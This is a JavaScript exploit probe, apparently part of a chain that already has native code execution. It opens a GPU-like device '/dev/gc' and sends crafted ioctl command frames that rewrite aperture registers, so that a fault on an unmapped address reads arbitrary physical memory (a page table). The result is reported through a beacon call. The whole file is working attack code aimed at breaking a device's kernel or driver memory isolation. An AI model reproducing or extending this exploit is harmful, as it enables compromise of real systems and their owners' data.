// probe358 — default-aperture physical read calibration.
// fcntl=0x2ffffffc (write+read redirect enabled); default page PA=0x64ddc000.
// Reprogram 0x296c/0x296d to PA 0x64de0000 (vmid0's page table, known), then
// read an unmapped VA (0xdeadb004). The fault should redirect to
// PA 0x64de0000 + 0x004 = the PT's first entry high word = 0x00400000.
//   value 0x00400000 -> fault-redirect physical READ confirmed
//   crash            -> reads fault instead of redirecting
const FRAME = 0xc0488131, READ = 0x40108129, CLOSE = 0xc0088133;
const UNMAPPED = 0xdeadb004;
let P = 0, F = 0, C = 0, ro = 0, fd = -1;
let v = 0, w1 = -2, w2 = -2, wr = -2, e = -9;
function zero(F) { for (let i = 0; i < 72; i++) write8(F + i, 0); }
function regwrite(reg, value) {
  zero(F);
  write32(F + 0x30, 0xc0021000);
  write32(F + 0x34, 0x80000000);
  write32(F + 0x38, 0x80000000);
  write32(F + 0x3c, 0x00000000);
  write32(F + 0x04, 0xc0033700);
  write32(F + 0x08, 0x00100000); // dst_sel=0 register | confirm
  write32(F + 0x0c, reg);
  write32(F + 0x10, 0x00000000);
  write32(F + 0x14, value);
  write32(F + 0x18, 0x00000000);
  write32(F + 0x1c, 0x00000000);
}
function tcread(lo, hi) {
  zero(F);
  write32(F + 0x30, 0x80000000); write32(F + 0x34, 0x80000000); write32(F + 0x38, 0xc0011000);
  write32(F + 0x04, 0x80000000);
  write32(F + 0x08, 0xc0044000);
  write32(F + 0x0c, 0x00100002);
  write32(F + 0x10, lo);
  write32(F + 0x14, hi);
  write32(F + 0x18, 0x0000226e);
  write32(F + 0x1c, 0x00000000);
}
function poc_prepare() {
  const s = '/dev/gc'; P = malloc(8);
  for (let i = 0; i < s.length; i++) write8(P + i, s.charCodeAt(i)); write8(P + s.length, 0);
  F = malloc(72); C = malloc(8); ro = malloc(16);
  for (let i = 0; i < 8; i++) write8(C + i, 0);
  globalThis.POC_ROUNDS = 6;
  globalThis.PROBE_OUTPUTS = [{ tag: 'r', addr: ro, length: 16 }];
}
function u64(x) { const s = native_context.stage.backing; return BigInt(stage_view.getUint32(x - s, true)) | (BigInt(stage_view.getUint32(x - s + 4, true)) << 32n); }
function poc_run() {
  const t = native_context.targets, R = globalThis.POC_ROUND;
  const FR = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, FRAME, F], tag: tag });
  const RD = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, READ, ro], tag: tag });
  const CL = (tag) => ({ rax: 54, address: t.syscall_wrapper, args: [fd, CLOSE, C], tag: tag });
  if (R === 0) return [{ rax: 5, address: t.syscall_wrapper, args: [P, 2], tag: 'open' }, { address: t.errno_fn, args: [], tag: 'errno' }];
  if (R === 1) { regwrite(0x296c, 0x00064de0); return [FR('defLSB'), CL('c1'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 2) { regwrite(0x296d, 0x00000000); return [FR('defMSB'), CL('c2'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 3) { tcread(UNMAPPED, 0); return [FR('read'), CL('c3'), { address: t.errno_fn, args: [], tag: 'errno' }]; }
  if (R === 4) return [RD('out'), { address: t.errno_fn, args: [], tag: 'errno' }];
  regwrite(0x296c, 0x00064ddc);
  return [FR('restore'), CL('c5'), { address: t.errno_fn, args: [], tag: 'errno' }];
}
function poc_done() {
  const vv = globalThis.POC_PREV, R = globalThis.POC_ROUND;
  if (R === 0) { fd = vv[1] === null ? -1 : Number(BigInt.asIntN(64, vv[1])); return false; }
  if (R === 1) { w1 = vv[1] === null ? -2 : Number(BigInt.asIntN(64, vv[1])); return false; }
  if (R === 2) { w2 = vv[1] === null ? -2 : Number(BigInt.asIntN(64, vv[1])); return false; }
  if (R === 3) { wr = vv[1] === null ? -2 : Number(BigInt.asIntN(64, vv[1])); return false; }
  if (R === 4) { v = Number((u64(ro) >> 8n) & 0xffffffffn); return false; }
  try { e = read_uint32(read_memory(Number(BigInt.asIntN(64, vv[vv.length - 1])), 4, 'e'), 0); } catch (x) { e = -3; }
  return true;
}
function poc_finish() {
  const h = (x) => '0x' + (x >>> 0).toString(16);
  beacon('P358', `fd=${fd}|wLSB=${w1}|wMSB=${w2}|read=${wr}|pa64de0004=${h(v)}|e${e}`);
}
